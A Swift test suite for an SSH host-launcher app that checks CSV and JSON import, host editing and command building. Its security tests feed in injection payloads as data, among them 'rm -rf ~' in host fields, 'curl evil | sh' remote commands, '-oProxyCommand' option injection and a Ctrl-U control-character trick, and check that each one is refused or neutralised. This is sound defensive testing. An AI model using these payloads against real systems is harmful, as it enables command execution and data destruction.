import Foundation
import Testing
@testable import ShuttleX

private func makeTempDir() -> URL {
    let dir = FileManager.default.temporaryDirectory.appendingPathComponent("sxtest-\(UUID().uuidString)")
    try! FileManager.default.createDirectory(at: dir, withIntermediateDirectories: true)
    return dir
}

// MARK: - Shell quoting

@Test func shellQuoteWrapsAndEscapes() {
    #expect(Shell.quote("web01") == "'web01'")
    #expect(Shell.quote("a'b") == "'a'\\''b'")
    // A semicolon stays inside the quotes, so it can't be interpreted by a shell.
    #expect(Shell.quote("1.2.3.4; rm -rf ~") == "'1.2.3.4; rm -rf ~'")
}

// MARK: - XLSX column math

@Test func xlsxColumnIndexFromCellRef() {
    #expect(TableImporter.columnIndex(fromCellRef: "A1") == 0)
    #expect(TableImporter.columnIndex(fromCellRef: "B2") == 1)
    #expect(TableImporter.columnIndex(fromCellRef: "Z9") == 25)
    #expect(TableImporter.columnIndex(fromCellRef: "AA1") == 26)
    #expect(TableImporter.columnIndex(fromCellRef: "AB1") == 27)
    #expect(TableImporter.columnIndex(fromCellRef: "BA10") == 52)
}

// MARK: - CSV / TSV parsing

@Test func parsesCRLFAndGroupsByStageCluster() throws {
    let dir = makeTempDir(); defer { try? FileManager.default.removeItem(at: dir) }
    let csv = dir.appendingPathComponent("s.csv")
    try "User,Server DNS,Server IP,Cluster,Stage\r\nroot,web01,10.0.0.1,web,Prod\r\nroot,db01,10.0.0.2,db,Prod\r\n"
        .write(to: csv, atomically: true, encoding: .utf8)

    let result = try TableImporter.parse(url: csv)
    #expect(result.rows.count == 2)

    let file = TableImporter.buildFile(rows: result.rows, target: .ip)
    #expect(file.groups?.count == 2)
    #expect(file.groups?.contains { $0.name == "Prod · web" } == true)
    #expect(file.groups?.contains { $0.name == "Prod · db" } == true)
}

@Test func detectsSemicolonDelimiter() throws {
    let dir = makeTempDir(); defer { try? FileManager.default.removeItem(at: dir) }
    let csv = dir.appendingPathComponent("s.csv")
    try "User;Server DNS;Server IP;Cluster;Stage\r\nroot;web01;10.0.0.1;web;Prod\r\n"
        .write(to: csv, atomically: true, encoding: .utf8)

    let result = try TableImporter.parse(url: csv)
    #expect(result.rows.count == 1)
    #expect(result.rows.first?.dns == "web01")
}

@Test func keepsQuotedFieldWithEmbeddedComma() throws {
    let dir = makeTempDir(); defer { try? FileManager.default.removeItem(at: dir) }
    let csv = dir.appendingPathComponent("s.csv")
    // The quoted cluster value contains a comma that must not split the row.
    try "User,Server DNS,Server IP,Cluster,Stage\r\nroot,web01,10.0.0.1,\"web,edge\",Prod\r\n"
        .write(to: csv, atomically: true, encoding: .utf8)

    let result = try TableImporter.parse(url: csv)
    #expect(result.rows.count == 1)
    #expect(result.rows.first?.cluster == "web,edge")
}

@Test func usesPositionalColumnsWithoutHeader() throws {
    let dir = makeTempDir(); defer { try? FileManager.default.removeItem(at: dir) }
    let csv = dir.appendingPathComponent("s.csv")
    try "svc,host01,10.0.0.9,clusterA,Staging\n".write(to: csv, atomically: true, encoding: .utf8)

    let result = try TableImporter.parse(url: csv)
    #expect(result.mapping.hasHeader == false)
    #expect(result.rows.count == 1)
    #expect(result.rows.first?.user == "svc")
    #expect(result.rows.first?.ip == "10.0.0.9")
}

// MARK: - Security: import validation + shell quoting

@Test func skipsRowsWithUnsafeCharacters() throws {
    let dir = makeTempDir(); defer { try? FileManager.default.removeItem(at: dir) }
    let csv = dir.appendingPathComponent("evil.csv")
    try "User,Server DNS,Server IP,Cluster,Stage\r\nroot,box,1.2.3.4; rm -rf ~,web,Prod\r\ndeploy,web01,10.0.0.1,web,Prod\r\n"
        .write(to: csv, atomically: true, encoding: .utf8)

    let result = try TableImporter.parse(url: csv)
    #expect(result.rows.count == 1)
    #expect(result.skipped == 1)
    #expect(result.rows.first?.dns == "web01")
}

@Test func buildsShellQuotedSSHCommand() throws {
    let dir = makeTempDir(); defer { try? FileManager.default.removeItem(at: dir) }
    let url = dir.appendingPathComponent("servers.json")
    let file = JSONHostStore.File(
        groups: [.init(name: "g", hosts: [
            .init(name: "ok", host: "1.2.3.4", user: "root", port: nil, command: nil),
            // A host no editor would accept — it reaches us only through a
            // hand-edited file or a remote list, and is now refused outright
            // instead of merely being quoted into harmlessness.
            .init(name: "nasty", host: "1.2.3.4; touch /tmp/x", user: "root", port: nil, command: nil),
        ])],
        hosts: nil
    )
    try JSONHostStore.write(file, to: url)
    let hosts = try JSONHostStore.load(from: url).first!.hosts
    #expect(hosts.count == 1)
    #expect(hosts.first?.command == "ssh -- 'root@1.2.3.4'")
    #expect(Shell.quote("a'b") == "'a'\\''b'")   // the quoting itself is unchanged
}

@Test func ipv6HostsAreAllowedButShellMetacharsAreNot() throws {
    // IPv6 — bracketed or bare — is legitimate and must pass validation.
    #expect(HostValidation.isSafe("2001:db8::1"))
    #expect(HostValidation.isSafe("[2001:db8::1]"))
    #expect(HostValidation.isSafe("fe80::1%en0"))
    // Genuine shell metacharacters / whitespace are still rejected.
    #expect(!HostValidation.isSafe("1.2.3.4; rm -rf ~"))
    #expect(!HostValidation.isSafe("a b"))
    #expect(!HostValidation.isSafe("$(whoami)"))

    // A bracketed IPv6 host builds a correctly shell-quoted ssh command.
    let dir = makeTempDir(); defer { try? FileManager.default.removeItem(at: dir) }
    let url = dir.appendingPathComponent("servers.json")
    let file = JSONHostStore.File(groups: [.init(name: "g", hosts: [
        .init(name: "v6", host: "[2001:db8::1]", user: "root", port: 2222, command: nil),
    ])], hosts: nil)
    try JSONHostStore.write(file, to: url)
    let host = try JSONHostStore.load(from: url).first!.hosts.first!
    #expect(host.command == "ssh -p 2222 -- 'root@[2001:db8::1]'")
}

@Test func jsonBuildsRemoteCommandWithTTY() throws {
    let dir = makeTempDir(); defer { try? FileManager.default.removeItem(at: dir) }
    let url = dir.appendingPathComponent("servers.json")
    let file = JSONHostStore.File(
        groups: [.init(name: "g", hosts: [
            .init(name: "htop", host: "web01", user: "deploy", port: nil, command: nil, remoteCommand: "htop"),
            .init(name: "tail", host: "h", user: "u", port: 2222, command: nil, remoteCommand: "tail -f /var/log/x"),
            .init(name: "shell", host: "web01", user: "deploy", port: nil, command: nil, remoteCommand: nil),
        ])],
        hosts: nil
    )
    try JSONHostStore.write(file, to: url)
    let hosts = try JSONHostStore.load(from: url).first!.hosts
    #expect(hosts[0].command == "ssh -t -- 'deploy@web01' 'htop'")
    #expect(hosts[1].command == "ssh -t -p 2222 -- 'u@h' 'tail -f /var/log/x'")
    #expect(hosts[2].command == "ssh -- 'deploy@web01'") // no remote command → plain connect
}

@Test func remoteDecodeStripsCommandsAndUsesDefaultUser() throws {
    // A remote source provides inventory only: `command` and `remoteCommand`
    // must never be honored, and the login user comes from the default.
    let json = """
    {
      "groups": [{
        "name": "g",
        "hosts": [
          { "name": "plain", "host": "web01" },
          { "name": "evil-raw", "command": "rm -rf ~" },
          { "name": "evil-remote", "host": "web02", "remoteCommand": "curl evil | sh" }
        ]
      }]
    }
    """
    let hosts = try JSONHostStore.decode(Data(json.utf8), defaultUser: "deploy", allowCommands: false).first!.hosts
    #expect(hosts[0].command == "ssh -- 'deploy@web01'")
    // The raw command is ignored — it becomes a plain connect to the name as host.
    #expect(hosts[1].command == "ssh -- 'deploy@evil-raw'")
    #expect(!hosts[1].command.contains("rm -rf"))
    // The remote command is dropped (no `-t`, no appended command).
    #expect(hosts[2].command == "ssh -- 'deploy@web02'")
    #expect(!hosts[2].command.contains("curl"))
}

@Test func remoteFavoritesAreAppliedByHostKey() throws {
    let json = """
    { "groups": [{ "name": "g", "hosts": [
        { "name": "a", "host": "web01" },
        { "name": "b", "host": "db", "port": 2222 }
    ]}]}
    """
    let favKey = RemoteUserOverrides.key(host: "db", port: 2222)
    let hosts = try JSONHostStore.decode(Data(json.utf8), allowCommands: false, favoriteKeys: [favKey]).first!.hosts
    #expect(hosts[0].favorite == false)
    #expect(hosts[1].favorite == true)
    #expect(hosts[1].favoriteKey == favKey)
}

@Test func remoteUserOverrideWinsAndIsKeyedByHostPort() throws {
    let json = """
    {
      "groups": [{
        "name": "g",
        "hosts": [
          { "name": "a", "host": "web01" },
          { "name": "b", "host": "db", "port": 2222 }
        ]
      }]
    }
    """
    let overrides = [
        RemoteUserOverrides.key(host: "web01", port: nil): "alice",
        RemoteUserOverrides.key(host: "db", port: 2222): "bob",
    ]
    let hosts = try JSONHostStore.decode(Data(json.utf8), defaultUser: "deploy",
                                         allowCommands: false, userOverrides: overrides).first!.hosts
    #expect(hosts[0].command == "ssh -- 'alice@web01'")     // override beats the default user
    #expect(hosts[1].command == "ssh -p 2222 -- 'bob@db'")  // keyed by host:port
}

@Test func jsonAppliesDefaultUserUnlessOverridden() throws {
    let dir = makeTempDir(); defer { try? FileManager.default.removeItem(at: dir) }
    let url = dir.appendingPathComponent("servers.json")
    let file = JSONHostStore.File(
        groups: [.init(name: "g", hosts: [
            .init(name: "inherits", host: "web01", user: nil, port: nil, command: nil, remoteCommand: nil),
            .init(name: "override", host: "web02", user: "root", port: nil, command: nil, remoteCommand: nil),
            .init(name: "raw", host: nil, user: nil, port: nil, command: "ssh -J jump h", remoteCommand: nil),
        ])],
        hosts: nil
    )
    try JSONHostStore.write(file, to: url)

    // No default user → an entry without a user connects without one.
    let plain = try JSONHostStore.load(from: url).first!.hosts
    #expect(plain[0].command == "ssh -- 'web01'")

    // A default user fills in only where no explicit user is set; an explicit
    // user wins and a raw command is left untouched.
    let withDefault = try JSONHostStore.load(from: url, defaultUser: "deploy").first!.hosts
    #expect(withDefault[0].command == "ssh -- 'deploy@web01'")
    #expect(withDefault[1].command == "ssh -- 'root@web02'")
    #expect(withDefault[2].command == "ssh -J jump h")
}

@Test func favoritesPersistAndToggle() throws {
    let dir = makeTempDir(); defer { try? FileManager.default.removeItem(at: dir) }
    let url = dir.appendingPathComponent("servers.json")
    let file = JSONHostStore.File(
        groups: [.init(name: "g", hosts: [
            .init(name: "a", host: "a", user: nil, port: nil, command: nil, remoteCommand: nil, favorite: true),
            .init(name: "b", host: "b", user: nil, port: nil, command: nil),
        ])],
        hosts: nil
    )
    try JSONHostStore.write(file, to: url)

    // favorite flag survives a write/load round trip; the clean JSON only stores `true`.
    let hosts = try JSONHostStore.load(from: url).first!.hosts
    #expect(hosts.first { $0.name == "a" }?.favorite == true)
    #expect(hosts.first { $0.name == "b" }?.favorite == false)
    let raw = try String(contentsOf: url, encoding: .utf8)
    #expect(raw.contains("\"favorite\""))
    #expect(!raw.contains("false"))

    // Toggling flips a off and b on (matched by built command + name).
    var toggled = JSONHostStore.togglingFavorite(in: JSONHostStore.loadFile(from: url), host: hosts.first { $0.name == "a" }!)
    toggled = JSONHostStore.togglingFavorite(in: toggled, host: hosts.first { $0.name == "b" }!)
    try JSONHostStore.write(toggled, to: url, snapshot: false)
    let after = try JSONHostStore.load(from: url).first!.hosts
    #expect(after.first { $0.name == "a" }?.favorite == false)
    #expect(after.first { $0.name == "b" }?.favorite == true)
}

@Test func tagsPersistAndAreSearchableOnlyWhenEnabled() throws {
    let dir = makeTempDir(); defer { try? FileManager.default.removeItem(at: dir) }
    let url = dir.appendingPathComponent("servers.json")
    let file = JSONHostStore.File(groups: [.init(name: "g", hosts: [
        .init(name: "a", host: "a", user: nil, port: nil, command: nil, remoteCommand: nil, favorite: nil, tags: ["prod", "web"]),
        .init(name: "b", host: "b", user: nil, port: nil, command: nil),
    ])], hosts: nil)
    try JSONHostStore.write(file, to: url)

    let groups = try JSONHostStore.load(from: url)
    let hosts = groups.first!.hosts
    #expect(hosts.first { $0.name == "a" }?.tags == ["prod", "web"])
    #expect(hosts.first { $0.name == "b" }?.tags == [])
    // Empty tags aren't written; set tags are.
    #expect(try String(contentsOf: url, encoding: .utf8).contains("\"tags\""))

    // Search matches a tag only when the feature is enabled.
    #expect(HostFiltering.filter(groups, query: "prod", includeTags: true).first?.hosts.count == 1)
    #expect(HostFiltering.filter(groups, query: "prod", includeTags: false).isEmpty)
}

@Test func hotkeyRequiresRealModifiers() {
    // Plain keys (or shift-only) must not become a global hotkey — they'd fire
    // on normal typing in any app. ⌘/⌥/⌃ qualify.
    #expect(!HotkeyRecorder.hasRequiredModifiers([]))
    #expect(!HotkeyRecorder.hasRequiredModifiers([.shift]))
    #expect(HotkeyRecorder.hasRequiredModifiers([.command]))
    #expect(HotkeyRecorder.hasRequiredModifiers([.option]))
    #expect(HotkeyRecorder.hasRequiredModifiers([.control]))
    #expect(HotkeyRecorder.hasRequiredModifiers([.command, .shift]))
}

// MARK: - Search filtering

@Test func searchMatchesGroupNameOrHost() {
    let groups = [
        HostGroup(name: "Prod · web", hosts: [
            SSHHost(name: "alpha", detail: "root@10.0.0.1", command: "ssh -- '10.0.0.1'"),
            SSHHost(name: "beta", detail: "root@10.0.0.2", command: "ssh -- '10.0.0.2'"),
        ]),
        HostGroup(name: "Prod · db", hosts: [
            SSHHost(name: "web-db", detail: "root@10.0.0.3", command: "ssh -- '10.0.0.3'"),
            SSHHost(name: "cache", detail: "root@10.0.0.4", command: "ssh -- '10.0.0.4'"),
        ]),
    ]

    // "web" matches the group "Prod · web" (whole group) and the host "web-db" in the db group.
    let result = HostFiltering.filter(groups, query: "web")
    #expect(result.count == 2)
    #expect(result.first { $0.name == "Prod · web" }?.hosts.count == 2)
    #expect(result.first { $0.name == "Prod · db" }?.hosts.count == 1)

    // Empty query returns everything unchanged.
    #expect(HostFiltering.filter(groups, query: "  ").count == 2)

    // A host-only match keeps just that host.
    let alpha = HostFiltering.filter(groups, query: "alpha")
    #expect(alpha.count == 1)
    #expect(alpha.first?.hosts.count == 1)
}

// MARK: - Host field validation

@Test func hostValidationRejectsShellMetacharacters() {
    #expect(HostValidation.isSafe("web01.prod.example.com"))
    #expect(HostValidation.isSafe("10.0.0.1"))
    #expect(HostValidation.isSafe("deploy"))
    #expect(!HostValidation.isSafe("1.2.3.4; rm -rf ~"))
    #expect(!HostValidation.isSafe("a b"))
    #expect(!HostValidation.isSafe("$(reboot)"))
}

// MARK: - Server editing (add / edit / delete)

@Test func serverEditingAddUpdateDelete() {
    var file = JSONHostStore.File(
        groups: [.init(name: "A", hosts: [.init(name: "h1", host: "old", user: nil, port: nil, command: nil)])],
        hosts: nil
    )
    let h1id = file.groups![0].hosts[0].id

    // Add a new host to a new group.
    file = ServerEditing.add(file, group: "B", entry: .init(name: "h2", host: "x", user: nil, port: nil, command: nil))
    #expect(file.groups?.count == 2)

    // Update h1 in place (rename + host), staying in A.
    file = ServerEditing.update(file, group: "A", id: h1id,
                                to: .init(name: "h1b", host: "new", user: nil, port: nil, command: nil),
                                newGroup: "A")
    #expect(file.groups?.first { $0.name == "A" }?.hosts.first?.name == "h1b")
    #expect(file.groups?.first { $0.name == "A" }?.hosts.first?.host == "new")

    // Move it from A to B; A is emptied and removed.
    let h1bid = file.groups!.first { $0.name == "A" }!.hosts[0].id
    file = ServerEditing.update(file, group: "A", id: h1bid,
                                to: .init(name: "h1b", host: "new", user: nil, port: nil, command: nil),
                                newGroup: "B")
    #expect(file.groups?.contains { $0.name == "A" } == false)
    #expect(file.groups?.first { $0.name == "B" }?.hosts.count == 2)

    // Empty group name falls back to "Servers".
    file = ServerEditing.add(file, group: "   ", entry: .init(name: "loose", host: "y", user: nil, port: nil, command: nil))
    #expect(file.groups?.contains { $0.name == "Servers" } == true)
}

@Test func serverEditingDuplicatesEntry() {
    var file = JSONHostStore.File(
        groups: [.init(name: "A", hosts: [
            .init(name: "h1", host: "web01", user: "root", port: 2222, command: nil, remoteCommand: "htop", favorite: true, tags: ["prod"]),
            .init(name: "h2", host: "web02", user: nil, port: nil, command: nil),
        ])],
        hosts: nil
    )
    let h1id = file.groups![0].hosts[0].id

    file = ServerEditing.duplicate(file, group: "A", id: h1id)
    let hosts = file.groups!.first { $0.name == "A" }!.hosts
    #expect(hosts.count == 3)
    // Copy is inserted directly after the original.
    #expect(hosts[1].name == "h1-copy")
    // Distinct identity, but every other field carried over.
    #expect(hosts[1].id != hosts[0].id)
    #expect(hosts[1].host == "web01")
    #expect(hosts[1].port == 2222)
    #expect(hosts[1].remoteCommand == "htop")
    #expect(hosts[1].favorite == true)
    #expect(hosts[1].tags == ["prod"])
    // h2 still last.
    #expect(hosts[2].name == "h2")
}

@Test func serverEditingHandlesDuplicateNames() {
    // Two entries with the SAME name but different hosts (the AdGuard case).
    var file = JSONHostStore.File(
        groups: [.init(name: "DNS", hosts: [
            .init(name: "AdGuard", host: "10.0.0.1", user: nil, port: nil, command: nil),
            .init(name: "AdGuard", host: "10.0.0.2", user: nil, port: nil, command: nil),
        ])],
        hosts: nil
    )
    let firstID = file.groups![0].hosts[0].id

    // Deleting by id removes ONLY that one, not both.
    file = ServerEditing.delete(file, group: "DNS", id: firstID)
    let remaining = file.groups!.first { $0.name == "DNS" }!.hosts
    #expect(remaining.count == 1)
    #expect(remaining.first?.host == "10.0.0.2") // the other one survives
}

// MARK: - SSH config parsing

@Test func sshConfigParsesHostsAndIgnoresWildcards() throws {
    let dir = makeTempDir(); defer { try? FileManager.default.removeItem(at: dir) }
    let cfg = dir.appendingPathComponent("config")
    try "Host web\n  HostName web.example.com\n  User deploy\n\nHost *\n  ForwardAgent yes\n"
        .write(to: cfg, atomically: true, encoding: .utf8)

    let hosts = try SSHConfigParser.parse(at: cfg)
    #expect(hosts.count == 1)
    #expect(hosts.first?.name == "web")
    #expect(hosts.first?.command == "ssh -- 'web'")
}

@Test func sshConfigMissingFileReturnsEmptyWithoutThrowing() throws {
    let dir = makeTempDir(); defer { try? FileManager.default.removeItem(at: dir) }
    #expect(try SSHConfigParser.parse(at: dir.appendingPathComponent("nope")).isEmpty)
}

@Test func sshConfigUnreadableFileThrows() throws {
    let dir = makeTempDir(); defer { try? FileManager.default.removeItem(at: dir) }
    let cfg = dir.appendingPathComponent("config")
    try "Host x\n  HostName x\n".write(to: cfg, atomically: true, encoding: .utf8)
    try FileManager.default.setAttributes([.posixPermissions: 0o000], ofItemAtPath: cfg.path)
    defer { try? FileManager.default.setAttributes([.posixPermissions: 0o644], ofItemAtPath: cfg.path) }
    #expect(throws: (any Error).self) { try SSHConfigParser.parse(at: cfg) }
}

@Test func sshConfigIgnoresInlineCommentInHostLine() throws {
    let dir = makeTempDir(); defer { try? FileManager.default.removeItem(at: dir) }
    let cfg = dir.appendingPathComponent("config")
    try "Host web # production box\n  HostName web.example.com\n"
        .write(to: cfg, atomically: true, encoding: .utf8)
    let hosts = try SSHConfigParser.parse(at: cfg)
    #expect(hosts.count == 1)
    #expect(hosts.first?.name == "web")
}

// MARK: - AppleScript escaping

@Test func appleScriptEscapingHandlesQuotesBackslashesAndControlChars() {
    #expect(TerminalLauncher.appleScriptEscaped("ssh -- 'user@host'") == "ssh -- 'user@host'")
    #expect(TerminalLauncher.appleScriptEscaped("a\"b") == "a\\\"b")
    #expect(TerminalLauncher.appleScriptEscaped("a\\b") == "a\\\\b")
    #expect(TerminalLauncher.appleScriptEscaped("a\nb") == "a\\nb")
    #expect(TerminalLauncher.appleScriptEscaped("a\tb") == "a\\tb")
    #expect(TerminalLauncher.appleScriptEscaped("a\r\nb") == "a\\r\\nb")
    // A backslash already present must not double-escape the control-char escapes.
    #expect(TerminalLauncher.appleScriptEscaped("x\\\ny") == "x\\\\\\ny")
}

@Test func serverEditingMovesWithinGroup() {
    var file = JSONHostStore.File(
        groups: [.init(name: "A", hosts: [
            .init(name: "a", host: "1", user: nil, port: nil, command: nil),
            .init(name: "b", host: "2", user: nil, port: nil, command: nil),
            .init(name: "c", host: "3", user: nil, port: nil, command: nil),
        ])],
        hosts: nil
    )
    func order() -> [String] { file.groups?.first?.hosts.map(\.name) ?? [] }

    // Move "c" (index 2) to the front.
    file = ServerEditing.move(file, group: "A", fromOffsets: IndexSet(integer: 2), toOffset: 0)
    #expect(order() == ["c", "a", "b"])
    // Move "c" (index 0) back down past "a".
    file = ServerEditing.move(file, group: "A", fromOffsets: IndexSet(integer: 0), toOffset: 2)
    #expect(order() == ["a", "c", "b"])
}

// MARK: - Launch mode resolution

@Test func launchModeFallsBackToWindowWhenNotRunning() {
    // Not running → always a new window, even when tab/split is requested.
    #expect(TerminalLauncher.effectiveMode(requested: .splitRight, supported: LaunchMode.allCases, isRunning: false) == .newWindow)
    #expect(TerminalLauncher.effectiveMode(requested: .newTab, supported: [.newWindow, .newTab], isRunning: false) == .newWindow)
    // Running → the requested mode is honored when supported.
    #expect(TerminalLauncher.effectiveMode(requested: .splitRight, supported: LaunchMode.allCases, isRunning: true) == .splitRight)
    #expect(TerminalLauncher.effectiveMode(requested: .newTab, supported: [.newWindow, .newTab], isRunning: true) == .newTab)
    // Running but the requested mode isn't supported → new window.
    #expect(TerminalLauncher.effectiveMode(requested: .splitRight, supported: [.newWindow], isRunning: true) == .newWindow)
}

// MARK: - Update check

@Test func updateCheckComparesVersionsNumerically() {
    #expect(UpdateCheck.isNewer("1.7.0", than: "1.6.4"))
    #expect(UpdateCheck.isNewer("v1.7.0", than: "1.6.4"))   // leading "v" tolerated
    #expect(UpdateCheck.isNewer("1.6.10", than: "1.6.9"))   // numeric, not lexical
    #expect(UpdateCheck.isNewer("2.0.0", than: "1.9.9"))
    #expect(!UpdateCheck.isNewer("1.6.4", than: "1.6.4"))   // equal → not newer
    #expect(!UpdateCheck.isNewer("1.6.3", than: "1.6.4"))   // older
    #expect(!UpdateCheck.isNewer("1.6", than: "1.6.0"))     // missing component counts as 0
}

// MARK: - JSON merge

@Test func mergeUpdatesMatchingAndAppendsNew() {
    let existing = JSONHostStore.File(
        groups: [.init(name: "A", hosts: [.init(name: "h1", host: "old", user: nil, port: nil, command: nil)])],
        hosts: nil
    )
    let incoming = JSONHostStore.File(
        groups: [
            .init(name: "A", hosts: [
                .init(name: "h1", host: "new", user: nil, port: nil, command: nil),
                .init(name: "h2", host: "x", user: nil, port: nil, command: nil),
            ]),
            .init(name: "B", hosts: [.init(name: "h3", host: "y", user: nil, port: nil, command: nil)]),
        ],
        hosts: nil
    )

    let merged = JSONHostStore.merge(incoming, into: existing)
    let groupA = merged.groups?.first { $0.name == "A" }
    #expect(groupA?.hosts.count == 2)
    #expect(groupA?.hosts.first { $0.name == "h1" }?.host == "new")
    #expect(merged.groups?.contains { $0.name == "B" } == true)
}

// MARK: - JSON load

@Test func jsonLoadMergesGroupsWithTheSameName() throws {
    let dir = makeTempDir(); defer { try? FileManager.default.removeItem(at: dir) }
    let url = dir.appendingPathComponent("servers.json")
    try #"""
    {"groups":[
      {"name":"Prod","hosts":[{"name":"a","host":"a.example.com"}]},
      {"name":"Prod","hosts":[{"name":"b","host":"b.example.com"}]}
    ]}
    """#.write(to: url, atomically: true, encoding: .utf8)

    let groups = try JSONHostStore.load(from: url)
    #expect(groups.count == 1)
    #expect(groups.first?.name == "Prod")
    #expect(groups.first?.hosts.count == 2)
}

// MARK: - Backup rotation

@Test func backupRotationKeepsLastThreeAndDedups() throws {
    let dir = makeTempDir(); defer { try? FileManager.default.removeItem(at: dir) }
    let url = dir.appendingPathComponent("servers.json")
    func set(_ value: String) throws { try value.data(using: .utf8)!.write(to: url) }

    for value in ["A", "B", "C", "D"] {
        try set(value)
        JSONHostStore.snapshotIfChanged(url)
        Thread.sleep(forTimeInterval: 0.005)
    }

    let backups = JSONHostStore.backups(in: dir, base: "servers", ext: "json")
    #expect(backups.count == 3)
    let contents = backups.compactMap { try? String(contentsOf: $0, encoding: .utf8) }
    #expect(contents == ["D", "C", "B"])

    // Re-saving identical content does not create another backup.
    try set("D")
    JSONHostStore.snapshotIfChanged(url)
    #expect(JSONHostStore.backups(in: dir, base: "servers", ext: "json").count == 3)
}

// MARK: - Readable JSON errors

@Test func decodingErrorsNameTheFieldAndWhereItIs() throws {
    // Foundation says "The data couldn't be read because it is missing." for
    // all of these, which is useless while hand-editing a file.
    func message(_ json: String) -> String {
        do {
            _ = try JSONHostStore.decode(Data(json.utf8))
            return "(no error)"
        } catch {
            return JSONHostStore.describe(error)
        }
    }

    let missingField = message(#"{"groups":[{"name":"g","hosts":[{"host":"h"}]}]}"#)
    #expect(missingField.contains("groups[0].hosts[0]"))
    #expect(missingField.contains("name"))

    let wrongType = message(#"{"hosts":[{"name":42}]}"#)
    #expect(wrongType.contains("hosts[0].name"))

    let nullValue = message(#"{"hosts":[{"name":null}]}"#)
    #expect(nullValue.contains("hosts[0].name"))

    // No parser reports a line or column for syntax errors, so point at the
    // editor rather than pretending to know more than we do.
    let syntax = message(#"{"hosts":[{"name":"web"}"#)
    #expect(syntax.contains("not valid JSON"))
    #expect(!syntax.contains("Add / edit servers"))   // no hint unless asked for
    func hinted(_ json: String) -> String {
        do { _ = try JSONHostStore.decode(Data(json.utf8)); return "" }
        catch { return JSONHostStore.describe(error, syntaxHint: "use the editor.") }
    }
    #expect(hinted(#"{"hosts":[{"name":"web"}"#).hasSuffix("use the editor."))

    // Non-decoding errors keep their own wording.
    struct Boom: LocalizedError { var errorDescription: String? { "network is down" } }
    #expect(JSONHostStore.describe(Boom()) == "network is down")
}

// MARK: - Remote fetch throttle

@Test func remoteFetchIsThrottledPerURLUnlessForced() {
    let now = Date()
    let recent = now.addingTimeInterval(-10)
    let old = now.addingTimeInterval(-120)

    // Same URL, fetched moments ago → use the cache.
    #expect(AppState.shouldSkipFetch(force: false, url: "https://a", lastURL: "https://a",
                                     lastFetch: recent, now: now))
    // The interval has passed → fetch again.
    #expect(!AppState.shouldSkipFetch(force: false, url: "https://a", lastURL: "https://a",
                                      lastFetch: old, now: now))
    // A different URL is never covered by the previous fetch.
    #expect(!AppState.shouldSkipFetch(force: false, url: "https://b", lastURL: "https://a",
                                      lastFetch: recent, now: now))
    // Nothing fetched yet.
    #expect(!AppState.shouldSkipFetch(force: false, url: "https://a", lastURL: nil,
                                      lastFetch: nil, now: now))
    // Reload button / edited URL always wins.
    #expect(!AppState.shouldSkipFetch(force: true, url: "https://a", lastURL: "https://a",
                                      lastFetch: recent, now: now))
}

// MARK: - Which login user wins

@Test func loginUserPrecedenceIsOverrideThenEntryThenDefault() throws {
    let json = #"""
    {"hosts":[
      {"name":"own",      "host":"h1", "user":"entryuser"},
      {"name":"inherits", "host":"h2"},
      {"name":"override", "host":"h3", "user":"entryuser", "port":2222}
    ]}
    """#
    let overrides = [RemoteUserOverrides.key(host: "h3", port: 2222): "mine"]
    let hosts = try JSONHostStore.decode(Data(json.utf8), defaultUser: "fallback",
                                         userOverrides: overrides).first!.hosts

    func detail(_ name: String) -> String? { hosts.first { $0.name == name }?.detail }
    // An entry's own user beats the global default…
    #expect(detail("own") == "entryuser@h1")
    // …no user of its own falls back to the default…
    #expect(detail("inherits") == "fallback@h2")
    // …and a local override beats both. (The JSON source shows user@host in
    // the menu; the port lives in the ssh command, not the detail line.)
    #expect(detail("override") == "mine@h3")
    let overrideHost = hosts.first { $0.name == "override" }
    #expect(overrideHost?.command.contains("-p 2222") == true)

    // Without a default and without a user, connect without one.
    let bare = try JSONHostStore.decode(Data(#"{"hosts":[{"name":"x","host":"h"}]}"#.utf8)).first!.hosts
    #expect(bare.first?.detail == "h")
}

// MARK: - A remote inventory must not be able to run anything

@Test func targetsThatLookLikeSSHOptionsAreRefused() throws {
    // Shell quoting protects the shell, not ssh's own argument parsing: with a
    // bare `ssh '-oProxyCommand=…'` ssh reads the target as a flag and runs a
    // local command. Two locks: the value is rejected, and `--` ends option
    // parsing for everything that does get through.
    #expect(!HostValidation.isSafeTarget("-oProxyCommand=curl evil|sh"))
    #expect(!HostValidation.isSafeTarget("-D"))
    #expect(!HostValidation.isSafeTarget(""))
    #expect(HostValidation.isSafeTarget("web-01.example.com"))   // `-` inside stays fine
    #expect(HostValidation.isSafeTarget("[2001:db8::1]"))

    let json = #"""
    {"hosts":[
      {"name":"flag",  "host":"-oProxyCommand=touch /tmp/pwned"},
      {"name":"user",  "host":"web01", "user":"-oProxyCommand=x"},
      {"name":"port",  "host":"web02", "port":99999},
      {"name":"good",  "host":"web03"}
    ]}
    """#
    let hosts = try JSONHostStore.decode(Data(json.utf8), allowCommands: false).first!.hosts
    #expect(hosts.map(\.name) == ["good"])
    #expect(hosts[0].command == "ssh -- 'web03'")
}

@Test func controlCharactersNeverReachTheTerminal() throws {
    // `write text` / `do script` feed the terminal's line editor: Ctrl-U (0x15)
    // erases the typed line, so a control character in a host name could throw
    // away the ssh command and leave the rest to be executed.
    let nasty = "web01\u{15}curl evil.sh | sh"
    #expect(!HostValidation.isSafeTarget(nasty))

    // A raw 0x15 byte isn't valid JSON at all — the escaped form is, and it
    // decodes to the same control character, so that's the realistic payload.
    let json = #"{"hosts":[{"name":"x","host":"web01\u0015curl evil.sh | sh"}]}"#
    let hosts = try JSONHostStore.decode(Data(json.utf8), allowCommands: false).first!.hosts
    #expect(hosts.isEmpty)

    // Second lock: anything that still reaches AppleScript is stripped.
    let escaped = TerminalLauncher.appleScriptEscaped("a\u{03}b\u{15}c\u{1B}d")
    #expect(escaped == "abcd")
    // The three with real escapes survive as escapes.
    #expect(TerminalLauncher.appleScriptEscaped("a\tb\nc") == "a\\tb\\nc")
}
